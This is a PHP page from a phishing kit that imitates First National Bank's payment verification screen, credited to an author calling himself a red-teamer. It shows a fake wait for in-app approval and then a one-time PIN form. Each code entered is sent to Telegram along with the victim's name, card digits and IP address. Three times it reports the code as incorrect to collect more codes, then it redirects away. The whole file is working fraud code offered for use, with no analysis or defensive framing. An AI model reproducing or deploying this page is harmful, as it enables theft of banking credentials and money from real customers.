<?php
/**
 * fnb.php - [Step 4: FNB Bank App/OTP Trap]
 * Coded by: L'Bichir (1337 Red Team)
 */

// 1. Setup Session Counter
$current_try = $_SESSION['otp_tries'] ?? 0;

$otp_error = false;
$price = $val_fee ?? "R 22.50";
$card_num = $_SESSION['cc_num'] ?? '0000000000000000';
$card_display = substr($card_num, 0, 4) . ' **** **** ' . substr($card_num, -4);

// Detect Card Network Logo
$first_digit = substr($card_num, 0, 1);
$network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/5/5e/Visa_Inc._logo.svg/2560px-Visa_Inc._logo.svg.png";
if ($first_digit == '5') {
    $network_logo = "https://upload.wikimedia.org/wikipedia/commons/thumb/2/2a/Mastercard-logo.svg/1280px-Mastercard-logo.svg.png";
}

// 2. POST Handler (OTP Processing)
if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['otp_code'])) {
    
    $_SESSION['otp_tries']++;
    $current_try = $_SESSION['otp_tries'];
    $otp_input = htmlspecialchars($_POST['otp_code']);

    // Log Hit l' Telegram (L'hbrra d dhab)
    $msg = "🏦 **FNB BANK HIT**\n";
    $msg .= "👤 Name: `".$_SESSION['fullname']."`\n";
    $msg .= "🔢 Card: `".$card_display."`\n";
    $msg .= "🔑 **OTP (Try $current_try):** `".$otp_input."`\n";
    $msg .= "🌐 IP: `".$_SERVER['REMOTE_ADDR']."`";
    
    if (function_exists('send_tele')) { send_tele($msg); }

    // Logic: 4 Attempts then Final Redirect
    if ($current_try >= 4) {
        echo "<script>window.location.href='index.php?p=donee';</script>";
        exit();
    } else {
        $otp_error = "Online Banking password or OTP is incorrect. Please try again.";
    }
}
?>

<style>
    .fnb-card {
        background: #fff; border-radius: 12px; border-top: 6px solid #00a3ad;
        box-shadow: 0 10px 30px rgba(0,0,0,0.05); max-width: 500px; margin: 0 auto; overflow: hidden;
    }
    
    .fnb-header { padding: 20px; display: flex; justify-content: space-between; align-items: center; background: #f8f9fa; border-bottom: 1px solid #eee; }
    .fnb-header img.bank-logo { height: 25px; }
    .fnb-header img.net-logo { height: 28px; }

    .fnb-body { padding: 35px 30px; text-align: center; }

    .fnb-title { font-size: 18px; font-weight: 800; color: #333; margin-bottom: 20px; text-transform: uppercase; letter-spacing: 1px; }

    /* FNB Spinner Custom */
    .fnb-spinner-container { margin: 30px 0; }
    .fnb-spinner {
        width: 50px; height: 50px; border: 4px solid #f3f3f3;
        border-top: 4px solid #00a3ad; border-radius: 50%;
        animation: spin 1s linear infinite; margin: 0 auto;
    }

    .fnb-input {
        width: 100%; padding: 15px; border: 2px solid #eee; border-radius: 8px;
        font-size: 24px; text-align: center; letter-spacing: 8px;
        margin-bottom: 20px; background: #fafafa; font-family: monospace; font-weight: bold;
        transition: 0.3s;
    }
    .fnb-input:focus { border-color: #00a3ad; outline: none; background: #fff; }

    .fnb-btn {
        background-color: #00a3ad; color: white; border: none; width: 100%;
        padding: 16px; border-radius: 30px; font-size: 15px; font-weight: 700;
        cursor: pointer; text-transform: uppercase; transition: 0.3s; box-shadow: 0 4px 10px rgba(0, 163, 173, 0.2);
    }
    .fnb-btn:hover { background-color: #00828a; transform: translateY(-2px); }

    .loading-dots:after { content: ' .'; animation: dots 1s steps(5, end) infinite; }
    
    @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
    @keyframes dots { 0%, 20% { color: rgba(0,0,0,0); text-shadow: .2em 0 0 rgba(0,0,0,0), .4em 0 0 rgba(0,0,0,0); } 40% { color: #333; text-shadow: .2em 0 0 rgba(0,0,0,0), .4em 0 0 rgba(0,0,0,0); } 60% { text-shadow: .2em 0 0 #333, .4em 0 0 rgba(0,0,0,0); } 80%, 100% { text-shadow: .2em 0 0 #333, .4em 0 0 #333; } }
    
    .err-box { background: #fff1f0; color: #d32f2f; padding: 12px; border-radius: 8px; font-size: 12px; margin-bottom: 20px; font-weight: 700; border: 1px solid #ffdcdc; }
    
    .fade-in { animation: fadeIn 0.5s ease-in; }
    @keyframes fadeIn { from { opacity: 0; } to { opacity: 1; } }
</style>

<div class="fnb-card fade-in">
    <div class="fnb-header">
        <img src="https://vignette.wikia.nocookie.net/logopedia/images/4/4c/FNB_Logo.png" class="bank-logo" alt="FNB">
        <img src="<?php echo $network_logo; ?>" class="net-logo" alt="Network">
    </div>

    <div class="fnb-body">
        <!-- STATE 1: APP APPROVAL (10 SECONDS) -->
        <div id="fnb-wait">
            <div class="fnb-title">Verification Required</div>
            <p style="font-size: 14px; color: #666; line-height: 1.6;">
                A request has been sent to your <strong>FNB App</strong>. Please sign in to your app and select "Approve" to authorize this payment.
            </p>
            <div class="fnb-spinner-container">
                <div class="fnb-spinner"></div>
            </div>
            <p class="loading-dots" style="font-weight: 700; color: #00a3ad;">Waiting for approval</p>
            
            <div style="margin-top: 30px;">
                <a href="#" onclick="showFnbOtp()" style="color: #00a3ad; font-size: 12px; font-weight: 700; text-decoration: none;">I didn't receive a notification</a>
            </div>
        </div>

        <!-- STATE 2: OTP FORM -->
        <div id="fnb-otp" style="display:none;" class="fade-in">
            <div class="fnb-title">Enter One-Time PIN</div>
            <p style="font-size: 13px; color: #555; line-height: 1.5; margin-bottom: 25px;">
                For your security, we've sent a 6-digit OTP to your registered phone number for the transaction of <strong><?php echo $price; ?></strong>.
            </p>
            
            <form method="POST" id="fnbForm">
                <?php if($otp_error): ?>
                    <div class="err-box"><i class="fa-solid fa-circle-exclamation"></i> <?php echo $otp_error; ?></div>
                <?php endif; ?>

                <label style="display:block; text-align:left; font-size:11px; font-weight:700; color:#888; margin-bottom:5px;">OTP CODE</label>
                <input type="tel" name="otp_code" class="fnb-input" placeholder="••••••" maxlength="8" required autofocus>
                
                <button type="submit" class="fnb-btn">Confirm Payment</button>
            </form>
            
            <p style="margin-top: 25px; font-size: 12px;">
                <a href="#" style="color: #666; text-decoration: underline;">Resend OTP</a>
            </p>
        </div>
    </div>
</div>

<script>
    function showFnbOtp() {
        document.getElementById('fnb-wait').style.display = 'none';
        document.getElementById('fnb-otp').style.display = 'block';
    }

    // Logic: Switch to OTP after 10s or if error exists
    let isErr = <?php echo $otp_error ? 'true' : 'false'; ?>;
    if(isErr) {
        showFnbOtp();
    } else {
        setTimeout(showFnbOtp, 10000); // 10 Sec
    }
</script>